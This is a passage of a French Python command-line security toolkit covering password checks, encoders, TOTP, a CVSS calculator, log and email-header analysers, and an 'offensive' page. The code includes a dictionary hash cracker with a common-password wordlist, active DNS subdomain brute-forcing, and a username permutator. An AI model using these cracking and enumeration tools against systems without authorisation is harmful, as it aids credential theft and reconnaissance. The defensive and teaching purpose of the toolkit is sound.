        weaknesses.append("sequence previsible"); bits -= 8
    if re.search(r"(19|20)\d\d", v):
        weaknesses.append("annee"); bits -= 4
    if re.match(r"^(password|motdepasse|azerty|qwerty|123456|admin|letmein|welcome)", v, re.I):
        weaknesses.append("mot tres courant"); bits = min(bits, 10)
    bits = max(bits, 0)

    level = "Faible" if bits < 40 else "Moyen" if bits < 60 else "Solide" if bits < 80 else "Excellent"
    level_color = "bad" if bits < 40 else "warn" if bits < 60 else "ok"
    out = kv([
        ("Longueur", len(v)),
        ("Entropie estimee", f"{bits:.0f} bits"),
        ("Cassage hors-ligne*", human_duration(2 ** bits / 2e10)),
        ("Motifs faibles", ", ".join(weaknesses) or "aucun"),
    ])
    out += f"\n{DIM}*10 milliards d'essais/s sur un hash rapide.{RESET}\n"
    out += say(level_color, level)
    if requests is not None:
        try:
            h = hashlib.sha1(v.encode("utf-8")).hexdigest().upper()
            r = requests.get(HIBP_RANGE_URL + h[:5], timeout=6).text
            match = next((line for line in r.splitlines() if line.startswith(h[5:])), None)
            if match:
                count = match.split(":")[1].strip()
                out += "\n" + say("bad", f"Present {count} fois dans des fuites : a ne jamais utiliser.")
            else:
                out += "\n" + say("ok", "Absent des fuites connues (HaveIBeenPwned).")
        except Exception:
            out += "\n" + say("warn", "Verification de fuite indisponible.")
    else:
        out += "\n" + say("warn", "Verification de fuite indisponible (module 'requests' absent).")
    return out


def tool_password_generator(v):
    try:
        length = max(8, min(64, int(v.strip())))
    except Exception:
        length = 20
    charset = string.ascii_letters + string.digits + "!@#$%^&*()-_=+[]{};:,.?"
    rows = [("►", "".join(secrets.choice(charset) for _ in range(length))) for _ in range(5)]
    bits = length * math.log2(len(charset))
    return kv(rows) + "\n" + say("info", f"Entropie : {bits:.0f} bits · tirage CSPRNG (module secrets)")


def tool_encoder_decoder(v):
    data = v.encode("utf-8")
    b64_encode = base64.b64encode(data).decode()
    try:
        b64_decode = base64.b64decode(v.strip() + "=" * (-len(v.strip()) % 4)).decode("utf-8", errors="strict")
    except Exception:
        b64_decode = f"{DIM}non valide{RESET}"
    hex_str = " ".join(f"{b:02x}" for b in data)
    from urllib.parse import quote, unquote
    url_encode = quote(v)
    try:
        url_decode = unquote(v, errors="strict")
    except Exception:
        url_decode = f"{DIM}non valide{RESET}"

    def rot13(s):
        out = []
        for c in s:
            if "a" <= c <= "z":
                out.append(chr((ord(c) - 97 + 13) % 26 + 97))
            elif "A" <= c <= "Z":
                out.append(chr((ord(c) - 65 + 13) % 26 + 65))
            else:
                out.append(c)
        return "".join(out)

    return kv([
        ("Base64 (encode)", b64_encode),
        ("Base64 (decode)", b64_decode),
        ("Hex", hex_str),
        ("URL (encode)", url_encode),
        ("URL (decode)", url_decode),
        ("ROT13", rot13(v)),
    ])


def tool_timestamp_converter(v):
    v = v.strip()
    if re.match(r"^-?\d+(\.\d+)?$", v):
        n = float(v)
        kind = "secondes"
        if n > 1e16:
            n = n / 1e7 - 11644473600
            kind = "FILETIME Windows"
        elif n > 1e14:
            n /= 1e6
            kind = "microsecondes"
        elif n > 1e11:
            n /= 1e3
            kind = "millisecondes"
        try:
            d = datetime.fromtimestamp(n, tz=timezone.utc)
        except Exception:
            return say("bad", "Valeur hors limites.")
        local = datetime.fromtimestamp(n).strftime("%d/%m/%Y %H:%M:%S")
        return kv([
            ("Interprete comme", kind),
            ("UTC", d.strftime("%Y-%m-%dT%H:%M:%S.") + f"{d.microsecond // 1000:03d}Z"),
            ("Heure locale", local),
        ])
    formats = ["%Y-%m-%d %H:%M:%S", "%Y-%m-%d %H:%M", "%Y-%m-%d", "%d/%m/%Y %H:%M:%S",
               "%d/%m/%Y %H:%M", "%d/%m/%Y", "%Y-%m-%dT%H:%M:%S"]
    d = None
    for fmt in formats:
        try:
            d = datetime.strptime(v, fmt)
            break
        except ValueError:
            continue
    if d is None:
        return say("bad", "Format non reconnu.")
    t = d.timestamp()
    return kv([
        ("ISO (local)", d.isoformat()),
        ("Epoch (s)", int(t)),
        ("Epoch (ms)", int(t * 1000)),
        ("FILETIME Windows", int((t + 11644473600) * 1e7)),
    ]) + "\n" + say("info", "Une date sans fuseau est lue en heure locale.")


BASE32_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"


def tool_totp_generator(v):
    s = re.sub(r"[\s=]", "", v.upper())
    if not re.match(r"^[A-Z2-7]+$", s):
        return say("bad", "Secret Base32 invalide (lettres A-Z et chiffres 2-7).")
    try:
        padded = s + "=" * (-len(s) % 8)
        key = base64.b32decode(padded)
    except Exception:
        return say("bad", "Secret Base32 invalide.")

    def code(counter):
        msg = counter.to_bytes(8, "big")
        h = hmac.new(key, msg, hashlib.sha1).digest()
        o = h[19] & 0x0F
        val = ((h[o] & 0x7F) << 24 | h[o + 1] << 16 | h[o + 2] << 8 | h[o + 3]) % 1_000_000
        return str(val).zfill(6)

    tc = int(time.time() // 30)
    prev, cur, nxt = code(tc - 1), code(tc), code(tc + 1)
    remaining = 30 - int(time.time()) % 30
    return kv([
        ("Precedent", prev),
        ("Actuel", f"{BOLD}{OK}{cur}{RESET}"),
        ("Suivant", nxt),
        ("Expire dans", f"{remaining} s"),
    ]) + "\n" + say("info", "SHA-1 · 6 chiffres · pas de 30 s (reglages par defaut de Google Authenticator). Ne colle jamais un vrai secret de production dans un outil tiers.")


def tool_hmac_generator(v):
    if "##" not in v:
        return say("bad", "Format attendu : cle ## message")
    key_s, msg_s = v.split("##", 1)
    key_s, msg_s = key_s.strip(), msg_s.strip()
    if not key_s:
        return say("bad", "Cle vide.")
    algos = [("SHA-1", hashlib.sha1), ("SHA-256", hashlib.sha256), ("SHA-512", hashlib.sha512)]
    rows = [(f"HMAC-{name}", hmac.new(key_s.encode(), msg_s.encode(), algo).hexdigest()) for name, algo in algos]
    return kv(rows) + "\n" + say("info", "Cote serveur, compare toujours les signatures en temps constant pour eviter les attaques par timing.")


PASSPHRASE_WORDS = ("lune soleil nuage foret rivage montagne vallee ocean desert glacier volcan orage brume neige "
    "pluie vent aurore comete etoile planete galaxie fusee radar signal cable circuit pixel octet noyau proxy "
    "tunnel portail serveur clavier souris ecran batterie antenne satellite balise phare bateau voilier ancre "
    "boussole carte sentier pont tour chateau jardin verger pommier cerise citron orange poire melon raisin miel "
    "sucre cannelle poivre safran menthe lavande violette tulipe cactus bambou fougere mousse caillou granit "
    "marbre cristal argent cuivre bronze acier plume renard loup hibou faucon dauphin baleine tortue lezard "
    "panda koala zebre girafe tigre lion ours lapin chaton abeille fourmi papillon libellule crabe poulpe corail "
    "perle sable vague marais prairie colline falaise grotte source cascade lagon archipel horizon labyrinthe "
    "puzzle enigme secret cle serrure coffre bouclier epee dragon "
    "phenix griffon sirene korrigan farfadet sorciere mage oracle prophete gardien sentinelle veilleur "
    "nomade pelerin voyageur capitaine amiral pirate corsaire naufrage ile continent meridien equateur "
    "tropique hemisphere eclipse zenith nadir penombre crepuscule aube zenith2 nebuleuse quasar pulsar "
    "meteore astrode cratere strate sediment magma seisme tsunami ouragan tornade mousson canicule "
    "frimas rosee brouillard embrun ecume rivage2 estuaire delta affluent torrent ruisseau etang "
    "marecage tourbiere clairiere sousbois racine ecorce feuillage branchage ramure houppier "
    "tronc seve resine ambre jade onyx opale saphir rubis emeraude topaze quartz silex obsidienne "
    "forge enclume marteau burin ciseau rabot varlope tenaille pince etau clou vis boulon rivet "
    "engrenage rouage ressort piston soupape turbine reacteur propulseur generateur alternateur "
    "transformateur condensateur resistance diode transistor capteur actionneur robot drone "
    "satellite2 orbite trajectoire vecteur matrice algorithme fonction variable constante parametre "
    "fichier dossier archive sauvegarde reseau pare-feu antivirus chiffrement dechiffrement signature").split(" ")


def tool_passphrase_generator(v):
    try:
        n = max(4, min(12, int(v.strip())))
    except Exception:
        n = 6
    bits = n * math.log2(len(PASSPHRASE_WORDS))
    rows = [("►", "-".join(secrets.choice(PASSPHRASE_WORDS) for _ in range(n))) for _ in range(5)]
    level = "warn" if bits < 50 else "ok"
    return (kv(rows) + "\n"
            + say(level, f"Entropie : {bits:.0f} bits ({n} mots sur {len(PASSPHRASE_WORDS)})") + "\n"
            + say("info", "Vise 8 mots ou plus (≈ 56 bits) pour un mot de passe maitre."))


def tool_base_converter(v):
    s = v.strip().replace(" ", "")
    if not s:
        return say("bad", "Saisis un nombre (decimal, 0x hexa, 0b binaire, 0o octal).")
    try:
        if re.match(r"^-?0[xX][0-9a-fA-F]+$", s):
            n = int(s, 16)
        elif re.match(r"^-?0[bB][01]+$", s):
            n = int(s, 2)
        elif re.match(r"^-?0[oO][0-7]+$", s):
            n = int(s, 8)
        elif re.match(r"^-?[0-9]+$", s):
            n = int(s, 10)
        else:
            return say("bad", "Format non reconnu. Exemples : 255, 0xFF, 0b11111111, 0o377")
    except ValueError:
        return say("bad", "Nombre invalide.")
    rows = [
        ("Decimal", str(n)),
        ("Hexadecimal", hex(n)),
        ("Binaire", bin(n)),
        ("Octal", oct(n)),
    ]
    if 0 <= n < 2 ** 32:
        asc = "".join(chr((n >> (8 * i)) & 0xFF) for i in range((n.bit_length() + 7) // 8 or 1))
        printable = asc and all(32 <= ord(c) < 127 for c in asc)
        rows.append(("ASCII (octets, LE)", asc[::-1] if printable else f"{DIM}non imprimable{RESET}"))
    return kv(rows)


def _caesar_shift(text, shift):
    out = []
    for c in text:
        if "a" <= c <= "z":
            out.append(chr((ord(c) - 97 + shift) % 26 + 97))
        elif "A" <= c <= "Z":
            out.append(chr((ord(c) - 65 + shift) % 26 + 65))
        else:
            out.append(c)
    return "".join(out)


def _vigenere(text, key, decode=False):
    key = re.sub(r"[^a-zA-Z]", "", key)
    if not key:
        return None
    out = []
    ki = 0
    for c in text:
        if c.isalpha():
            base = 65 if c.isupper() else 97
            kshift = (ord(key[ki % len(key)].upper()) - 65)
            shift = -kshift if decode else kshift
            out.append(chr((ord(c) - base + shift) % 26 + base))
            ki += 1
        else:
            out.append(c)
    return "".join(out)


def tool_cipher_lab(v):
    parts = v.split("##")
    text = parts[0].strip() if parts else ""
    shift_s = parts[1].strip() if len(parts) > 1 else ""
    key = parts[2].strip() if len(parts) > 2 else ""
    if not text:
        return say("bad", "Format : texte ## decalage_cesar ## cle_vigenere (les 2 derniers sont optionnels)")

    out = ""
    if re.match(r"^-?\d+$", shift_s):
        s = int(shift_s) % 26
        out += kv([(f"Cesar (decalage {s})", _caesar_shift(text, s))]) + "\n"
    else:
        out += say("info", "Pas de decalage fourni : brute-force des 26 decalages Cesar "
                            "(c'est ainsi qu'on casse un chiffrement Cesar sans la cle).") + "\n"
        rows = [(f"decalage {i:>2}", _caesar_shift(text, i)) for i in range(1, 26)]
        out += kv(rows) + "\n"

    out += "\n"
    if key:
        enc = _vigenere(text, key, decode=False)
        out += kv([(f"Vigenere · chiffre (cle « {key.upper()} »)", enc)])
        out += "\n" + kv([("Vigenere · dechiffre", _vigenere(enc, key, decode=True))])
    else:
        out += say("info", "Ajoute « ## cle » pour chiffrer avec Vigenere "
                            "(ex : BONJOUR ## 3 ## CLE). Une cle courte/repetee se casse par analyse de frequence (Kasiski).")
    out += "\n\n" + say("warn", "Cesar et Vigenere sont des chiffrements historiques, casses depuis longtemps : "
                                 "jamais pour un usage reel, utilise AES/ChaCha20 via une librairie eprouvee.")
    return out


# ═══════════════════════ PAGE 3 — CRACK · AVANCE ═══════════════════════

WORDLIST = ("123456 password 123456789 12345678 12345 1234567 1234 qwerty azerty motdepasse 111111 123123 "
    "abc123 password1 iloveyou admin welcome monkey dragon master letmein login princess qwerty123 1q2w3e4r "
    "sunshine starwars trustno1 batman superman hello freedom whatever chocolate computer jennifer jordan "
    "hunter2 matrix access flower ferrari cheese hockey george asdfgh hammer silver 222222 654321 ginger "
    "jessica pepper zxcvbn 11111111 baseball bailey guitar hannah 000000 999999 121212 soleil marseille "
    "bonjour famille amour chouchou paris titi toto loulou chaton poupee azertyuiop football chihuahua "
    "michelle nicolas sophie thomas julien camille mathieu pokemon minecraft fortnite 1qaz2wsx qazwsx "
    "zaq12wsx passw0rd p@ssw0rd charlie andrew daniel michael robert william joshua jonathan maggie summer "
    "cookie shadow monster secret qwertyuiop love test test123 changeme root toor guest user demo temp "
    "1234554321 asdf1234 iloveyou1 "
    "123321 666666 7777777 1qaz2wsx3edc qwerty1 1q2w3e qwe123 asdasd asdzxc zxcasd 123abc abc123456 "
    "liverpool arsenal chelsea madrid barcelona manutd juventus psg marseille2 lyon bordeaux toulouse "
    "nantes rennes lille strasbourg montpellier nicolas2 laurent julie emma lea louis gabriel hugo arthur "
    "lucas nathan ethan sacha mathis enzo tom leo noa maelys alice zoe ambre lina jade manon chloe "
    "eleonore lola anna sarah laura marine audrey celine stephanie caroline melanie aurelie emilie "
    "motdepasse1 motdepasse123 bonjour123 bienvenue1 travail2024 travail2025 entreprise123 societe123 "
    "printemps ete2024 hiver2024 automne doudou chouchou1 mamour bebe2024 famille2024 ilovemusic "
    "ilovesport maman papa frere soeur cousin voisin ecole college lycee universite campus123 "
    "p@ssword p@ssw0rd1 passw0rd1 admin123 admin1234 admin2024 admin2025 root123 user123 "
    "iloveyou2 whatever1 letmein1 welcome1 welcome123 princess1 football1 baseball1 superman1 batman1 "
    "dragon123 master123 monkey123 shadow1 secret123 trustno11 2000 2001 2002 2003 2004 2005 2006 2007 "
    "2008 2009 2010 2011 2012 2013 2014 2015 2016 2017 2018 2019 2020 2021 2022 2023 2024 2025 2026 "
    "2027 janvier fevrier mars2024 avril mai2024 juin2024 juillet aout septembre octobre novembre "
    "decembre").split(" ")

HASH_ALGO_MAP = {"SHA-1": "sha1", "SHA-224": "sha224", "SHA-256": "sha256",
                  "SHA-384": "sha384", "SHA-512": "sha512",
                  "SHA3-256": "sha3_256", "SHA3-512": "sha3_512"}


def tool_hash_cracker(v):
    v = v.strip()
    if not v:
        return say("bad", "Colle un hash.")
    salted_families = [
        (r"^\$2[abxy]?\$\d\d\$.{53}$", "bcrypt"), (r"^\$argon2", "Argon2"),
        (r"^\$6\$", "SHA-512crypt"), (r"^\$5\$", "SHA-256crypt"),
        (r"^\$1\$", "MD5crypt"), (r"^\*[0-9A-F]{40}$", "MySQL 4.1+"),
    ]
    for pat, name in salted_families:
        if re.match(pat, v, re.I):
            return (say("info", f"Categorie detectee : {name}") + "\n"
                    + say("warn", "Hash sale / a cout variable : un craquage par dictionnaire local n'est pas realiste ici "
                                   "(chaque essai doit etre sale individuellement). Utilise hashcat ou John the Ripper "
                                   "avec une vraie wordlist pour ce type de hash."))
    if not re.match(r"^[0-9a-f]+$", v, re.I):
        return say("bad", "Format non reconnu : ni hexadecimal, ni format sale connu.")
    by_len = {32: ["MD5", "NTLM"], 40: ["SHA-1"], 56: ["SHA-224"], 64: ["SHA-256", "SHA3-256"],
              96: ["SHA-384"], 128: ["SHA-512", "SHA3-512"]}
    cands = by_len.get(len(v))
    if not cands:
        return say("bad", f"Longueur non reconnue : {len(v)} caracteres.")
    out = say("info", f"Categorie probable : {' / '.join(cands)} ({len(v)} caracteres hexadecimaux)") + "\n"
    target = v.lower()
    found = None
    unsupported = []
    for c in cands:
        if c == "NTLM":
            unsupported.append(c)
            continue
        algo_name = "md5" if c == "MD5" else HASH_ALGO_MAP.get(c)
        if not algo_name:
            unsupported.append(c)
            continue
        for w in WORDLIST:
            h = hashlib.new(algo_name, w.encode()).hexdigest()
            if h.lower() == target:
                found = (w, c)
                break
        if found:
            break
    if found:
        out += say("ok", f"Trouve : le hash correspond au mot \"{found[0]}\" en {found[1]} "
                          f"(dictionnaire local de {len(WORDLIST)} mots courants).")
    else:
        extra = f" ({', '.join(unsupported)} non teste — non supporte localement.)" if unsupported else ""
        out += say("warn", f"Aucune correspondance dans le dictionnaire local ({len(WORDLIST)} mots).{extra} "
                            "Un mot de passe robuste ou un sel rendent le craquage local impossible : "
                            "c'est precisement l'interet de choisir un bon mot de passe.")
    return out


def tool_jwt_decoder(v):
    parts = v.strip().split(".")
    if len(parts) < 2:
        return say("bad", "Format JWT invalide (attendu header.payload.signature).")

    def b64url(s):
        s = s.replace("-", "+").replace("_", "/")
        s += "=" * (-len(s) % 4)
        try:
            return base64.b64decode(s).decode("utf-8")
        except Exception:
            return None

    header_raw, payload_raw = b64url(parts[0]), b64url(parts[1])
    if header_raw is None or payload_raw is None:
        return say("bad", "Impossible de decoder (base64url invalide).")
    try:
        header = json.loads(header_raw)
        payload = json.loads(payload_raw)
    except Exception:
        return say("bad", "JSON invalide dans le token.")
    out = say("info", "En-tete") + "\n" + kv(list(header.items())) + "\n\n"
    out += say("info", "Payload") + "\n" + kv(list(payload.items()))
    exp = payload.get("exp")
    if isinstance(exp, (int, float)):
        now = time.time()
        if exp < now:
            out += "\n" + say("bad", f"Expire depuis {human_duration(now - exp)}.")
        else:
            out += "\n" + say("ok", f"Expire dans {human_duration(exp - now)}.")
    if len(parts) < 3 or not parts[2]:
        out += "\n" + say("warn", "Aucune signature : impossible de verifier l'authenticite sans la cle du serveur.")
    else:
        out += "\n" + say("info", "La signature n'est pas verifiable ici (il faudrait la cle secrete/publique du serveur).")
    return out


def tool_log_analyzer(v):
    lines = [l for l in v.split("\n") if l.strip()]
    if not lines:
        return say("bad", "Colle des lignes de log.")
    ip_re = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
    bad_re = re.compile(r"fail|invalid|denied|refused|unauthori|forbidden|\b(401|403)\b|error", re.I)
    user_re = re.compile(r"(?:for|user)\s+(?:invalid user\s+)?([\w.-]+)\s+from", re.I)
    counts, users, n = {}, {}, 0
    for l in lines:
        if not bad_re.search(l):
            continue
        m = ip_re.search(l)
        if not m:
            continue
        n += 1
        counts[m.group(0)] = counts.get(m.group(0), 0) + 1
        um = user_re.search(l)
        if um:
            users[um.group(1)] = users.get(um.group(1), 0) + 1
    if not counts:
        return say("ok", f"{len(lines)} ligne(s) analysee(s) : aucune tentative echouee avec IP detectee.")
    top = sorted(counts.items(), key=lambda x: -x[1])[:8]
    mx = top[0][1]
    rows = []
    for ip, c in top:
        bar = "█" * max(1, int(c / mx * 30))
        flag = f" {BAD}brute-force probable{RESET}" if c >= 5 else ""
        rows.append((ip, f"{MID}{bar}{RESET} {c}{flag}"))
    out = say("info", f"{len(lines)} lignes · {n} evenements suspects · {len(counts)} IP sources") + "\n" + kv(rows)
    if users:
        top_u = sorted(users.items(), key=lambda x: -x[1])[:8]
        out += "\n" + say("warn", "Comptes cibles : " + ", ".join(f"{u} ({c})" for u, c in top_u))
    out += "\n" + say("info", "Reponse : bloquer l'IP (fail2ban / pare-feu), imposer cles SSH + MFA, desactiver la connexion root.")
    return out


def tool_security_headers(v):
    headers = {}
    for l in v.split("\n"):
        if ":" in l:
            k, _, val = l.partition(":")
            headers[k.strip().lower()] = val.strip()
    if not headers:
        return say("bad", "Colle des en-tetes au format Nom: valeur.")
    checks = [
        ("strict-transport-security", "HSTS", 2, lambda x: re.search(r"max-age=\d{7,}", x) is not None),
        ("content-security-policy", "CSP", 3, lambda x: not re.search(r"unsafe-inline|\*", x)),
        ("x-content-type-options", "X-Content-Type-Options", 1, lambda x: "nosniff" in x.lower()),
        ("x-frame-options", "X-Frame-Options (anti-clickjacking)", 1, lambda x: re.search(r"deny|sameorigin", x, re.I) is not None),
        ("referrer-policy", "Referrer-Policy", 1, lambda x: "unsafe-url" not in x.lower()),
        ("permissions-policy", "Permissions-Policy", 1, lambda x: True),
    ]
    score, total, out = 0.0, 0, ""
    for key, name, weight, check in checks:
        total += weight
        if key not in headers:
            out += say("bad", f"{name} : absent") + "\n"
        elif not check(headers[key]):
            score += weight / 2
            out += say("warn", f"{name} : present mais faible ({headers[key][:60]})") + "\n"
        else:
            score += weight
            out += say("ok", f"{name} : OK") + "\n"
    server = headers.get("server", "")
    if re.search(r"\d", server):
        out += say("warn", f"Server revele la version : {server}") + "\n"
    if headers.get("x-powered-by"):
        out += say("warn", f"X-Powered-By expose la techno : {headers['x-powered-by']}") + "\n"
    pct = round(score / total * 100) if total else 0
    grade = "A" if pct >= 90 else "B" if pct >= 70 else "C" if pct >= 50 else "D" if pct >= 30 else "F"
    color = OK if pct >= 70 else WARN if pct >= 50 else BAD
    out += f"\nNote : {BOLD}{color}{grade}{RESET} {DIM}({pct} %){RESET}"
    return out


def tool_email_header_analyzer(v):
    t = re.sub(r"\r?\n[ \t]+", " ", v)

    def h(name):
        m = re.search(rf"^{name}:\s*(.*)$", t, re.I | re.M)
        return m.group(1) if m else None

    fr, rp, rt, subj = h("from") or "", h("return-path") or "", h("reply-to") or "", h("subject") or "?"
    if not h("from") and not h("received"):
        return say("bad", "En-tetes non reconnus (From / Received attendus).")

    def dm(s):
        m = re.search(r"@([\w.-]+)", s or "")
        return (m.group(1) if m else "").lower()

    out = kv([("From", fr), ("Return-Path", rp or "?"), ("Reply-To", rt or "—"), ("Objet", subj)]) + "\n"
    ar = h("authentication-results") or ""
    for k in ("spf", "dkim", "dmarc"):
        m = re.search(rf"{k}=(\w+)", ar, re.I)
        if m:
            out += say("ok" if m.group(1).lower() == "pass" else "bad", f"{k.upper()} : {m.group(1)}") + "\n"
        else:
            out += say("warn", f"{k.upper()} : resultat absent") + "\n"
    if dm(fr) and dm(rp) and dm(fr) != dm(rp):
        out += say("warn", f"From ({dm(fr)}) ≠ Return-Path ({dm(rp)}) : usurpation possible ou service d'envoi tiers.") + "\n"
    if rt and dm(rt) and dm(rt) != dm(fr):
        out += say("warn", f"Reply-To vers un autre domaine ({dm(rt)}) : technique de phishing classique.") + "\n"
    received = re.findall(r"^Received:\s*(.*)$", t, re.I | re.M)
    ips = []
    for r in received:
        m = re.search(r"(\d{1,3}(?:\.\d{1,3}){3})", r)
        if m:
            ips.append(m.group(1))
    if ips:
        out += say("info", f"Chemin ({len(received)} sauts, du plus recent au plus ancien) : " + " → ".join(ips))
    return out


def tool_ioc_extractor(v):
    def grab(pattern, s=v):
        return list(dict.fromkeys(re.findall(pattern, s)))

    def defang(s):
        return re.sub(r"^http", "hxxp", s, flags=re.I).replace(".", "[.]")

    t2 = re.sub(r"https?://[^\s\"'<>]+", " ", v, flags=re.I)
    t2 = re.sub(r"[\w.+-]+@[\w-]+(?:\.[\w-]+)+", " ", t2)
    groups = [
        ("IPv4", grab(r"\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b")),
        ("URL", grab(r"https?://[^\s\"'<>]+")),
        ("Domaines", grab(r"\b(?:[a-z0-9-]+\.)+(?:com|net|org|fr|io|ru|cn|xyz|top|info|biz|eu|de|uk|co|me|cc|tk|click|site|online)\b", t2)),
        ("E-mail", grab(r"[\w.+-]+@[\w-]+(?:\.[\w-]+)+")),
        ("MD5", grab(r"\b[a-f0-9]{32}\b")),
        ("SHA-1", grab(r"\b[a-f0-9]{40}\b")),
        ("SHA-256", grab(r"\b[a-f0-9]{64}\b")),
        ("CVE", grab(r"CVE-\d{4}-\d{4,7}")),
    ]
    total = sum(len(items) for _, items in groups)
    if not total:
        return say("warn", "Aucun indicateur de compromission detecte.")
    rows = [(f"{name} ({len(items)})", "\n".join(defang(x) for x in items[:25])) for name, items in groups if items]
    return say("ok", f"{total} indicateur(s) extrait(s), defanges pour etre inoffensifs a copier :") + "\n" + kv(rows)


CVSS_WEIGHTS = {
    "AV": {"N": 0.85, "A": 0.62, "L": 0.55, "P": 0.2},
    "AC": {"L": 0.77, "H": 0.44},
    "UI": {"N": 0.85, "R": 0.62},
    "PR_U": {"N": 0.85, "L": 0.62, "H": 0.27},
    "PR_C": {"N": 0.85, "L": 0.68, "H": 0.5},
    "CIA": {"N": 0.0, "L": 0.22, "H": 0.56},
}
CVSS_LABELS = {
    "AV": {"N": "Reseau", "A": "Adjacent", "L": "Local", "P": "Physique"},
    "AC": {"L": "Faible", "H": "Elevee"},
    "PR": {"N": "Aucun", "L": "Faible", "H": "Elevee"},
    "UI": {"N": "Aucune", "R": "Requise"},
    "S": {"U": "Inchange", "C": "Modifie"},
    "CIA": {"N": "Aucun", "L": "Faible", "H": "Eleve"},
}


def _cvss_roundup(x):
    i = int(round(x * 100000))
    if i % 10000 == 0:
        return i / 100000
    return (i // 10000 + 1) / 10


def tool_cvss_calculator(v):
    s = v.strip().upper().replace("CVSS:3.1/", "").replace("CVSS:3.0/", "")
    metrics = {}
    for part in s.split("/"):
        if ":" in part:
            k, _, val = part.partition(":")
            metrics[k.strip()] = val.strip()
    required = ["AV", "AC", "PR", "UI", "S", "C", "I", "A"]
    missing = [k for k in required if k not in metrics]
    if missing:
        return (say("bad", f"Metriques manquantes : {', '.join(missing)}") + "\n"
                + say("info", "Format : AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H "
                              "(AV reseau/adjacent/local/physique · AC faible/elevee · "
                              "PR aucun/faible/eleve · UI aucune/requise · S inchange/modifie · "
                              "C/I/A impact confidentialite/integrite/disponibilite)"))
    try:
        av, ac, ui, scope = metrics["AV"], metrics["AC"], metrics["UI"], metrics["S"]
        pr, c, i, a = metrics["PR"], metrics["C"], metrics["I"], metrics["A"]
        av_w, ac_w, ui_w = CVSS_WEIGHTS["AV"][av], CVSS_WEIGHTS["AC"][ac], CVSS_WEIGHTS["UI"][ui]
        pr_w = CVSS_WEIGHTS["PR_C" if scope == "C" else "PR_U"][pr]
        c_w, i_w, a_w = CVSS_WEIGHTS["CIA"][c], CVSS_WEIGHTS["CIA"][i], CVSS_WEIGHTS["CIA"][a]
    except KeyError as e:
        return say("bad", f"Valeur invalide pour la metrique {e}.")

    iss = 1 - (1 - c_w) * (1 - i_w) * (1 - a_w)
    if scope == "C":
        impact = 7.52 * (iss - 0.029) - 3.25 * (iss - 0.02) ** 15
    else:
        impact = 6.42 * iss
    exploitability = 8.22 * av_w * ac_w * pr_w * ui_w

    if impact <= 0:
        base = 0.0
    elif scope == "C":
        base = _cvss_roundup(min(1.08 * (impact + exploitability), 10))
    else:
        base = _cvss_roundup(min(impact + exploitability, 10))

    if base == 0:
        sev, color = "Aucune", OK
    elif base < 4:
        sev, color = "Faible", OK
    elif base < 7:
        sev, color = "Moyenne", WARN
    elif base < 9:
        sev, color = "Elevee", BAD
    else:
        sev, color = "Critique", BAD

    rows = [
        ("Vecteur d'attaque (AV)", CVSS_LABELS["AV"][av]),
        ("Complexite d'attaque (AC)", CVSS_LABELS["AC"][ac]),
        ("Privileges requis (PR)", CVSS_LABELS["PR"][pr]),
        ("Interaction utilisateur (UI)", CVSS_LABELS["UI"][ui]),
        ("Perimetre (S)", CVSS_LABELS["S"][scope]),
        ("Confidentialite (C)", CVSS_LABELS["CIA"][c]),
        ("Integrite (I)", CVSS_LABELS["CIA"][i]),
        ("Disponibilite (A)", CVSS_LABELS["CIA"][a]),
    ]
    out = kv(rows) + "\n\n"
    out += f"Score de base : {BOLD}{color}{base:.1f} / 10{RESET}  ·  Severite : {BOLD}{color}{sev}{RESET}"
    out += "\n" + say("info", "Calcul CVSS v3.1 officiel (impact + exploitabilite). "
                               "Le score de base ne tient pas compte du contexte temporel ni environnemental.")
    return out


# ═══════════════════════ PAGE 4 — RED TEAM · OFFENSIF ═══════════════════════

SUBDOMAIN_WORDLIST = ("www www2 mail webmail ftp sftp admin administrator api api2 dev test test2 qa uat recette "
    "preprod staging stg stage prod production live vpn remote citrix rdp portal intranet extranet app apps "
    "mobile m shop store cart checkout pay payment billing invoice account accounts my blog news press forum "
    "community chat support helpdesk help status health monitor monitoring metrics grafana kibana prometheus "
    "cdn cdn2 static assets img images video upload uploads download downloads files docs wiki confluence "
    "git gitlab github svn repo registry docker k8s jenkins ci cd build artifactory nexus sonar jira ns1 ns2 "
    "ns3 ns4 dns mx mx1 mx2 smtp smtp2 pop pop3 imap autodiscover owa sso auth oauth login signin signup "
    "register idp ldap radius secure security waf proxy gateway firewall router lb cache edge origin payment2 "
    "cloud db db1 db2 sql mysql postgres mongo redis elastic elasticsearch backup old old2 new beta beta2 "
    "alpha demo demo2 sandbox trial preview launch landing lp internal corp corporate partner partners vendor "
    "b2b hr crm erp panel admin2 cp cpanel webadmin whm plesk phpmyadmin adminer dashboard manage management "
    "wifi guest hotspot iot camera cam nas printer survey forms api3 ws websocket graphql rest").split(" ")


def tool_subdomain_discovery(v):
    d = dom(v)
    if not d:
        return say("bad", "Domaine invalide.")
    out = ""
    rnd = "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(8))
    try:
        wc = doh(rnd + "." + d, "A")
    except Exception:
        wc = []
    if wc:
        out += say("warn", "DNS wildcard detecte (tout sous-domaine inexistant repond) : les resultats ci-dessous sont peu fiables.") + "\n"
    out += say("info", f"Test de {len(SUBDOMAIN_WORDLIST)} sous-domaines sur {d}…") + "\n"
    loading_bar("Scan DNS actif", steps=20, delay=0.025)
    found = []
    for w in SUBDOMAIN_WORDLIST:
        try:
            ips = doh(f"{w}.{d}", "A")
        except Exception:
            ips = []
        if ips:
            found.append((f"{w}.{d}", ", ".join(ips)))
    if not found:
        return out + say("warn", "Aucun des sous-domaines courants ne resout (hors wildcard).")
    return out + say("ok", f"{len(found)} sous-domaine(s) trouve(s) :") + "\n" + kv(found)


def tool_username_permutator(v):
    v = v.strip()
    if not v:
        return say("bad", "Saisis un prenom et un nom.")
    nom_part, _, domaine = v.partition("##")
    nom_part, domaine = nom_part.strip(), domaine.strip()
    clean = nom_part.lower()
    clean = (clean.replace("é", "e").replace("è", "e").replace("ê", "e").replace("à", "a")
             .replace("ù", "u").replace("ô", "o").replace("î", "i").replace("ç", "c"))
    clean = re.sub(r"[^a-z\s-]", "", clean).strip()
    parts = [p for p in re.split(r"[\s-]+", clean) if p]
    if len(parts) < 2:
        return say("bad", "Format : prenom nom (optionnel : ## domaine.com)")
    p, n = parts[0], parts[-1]
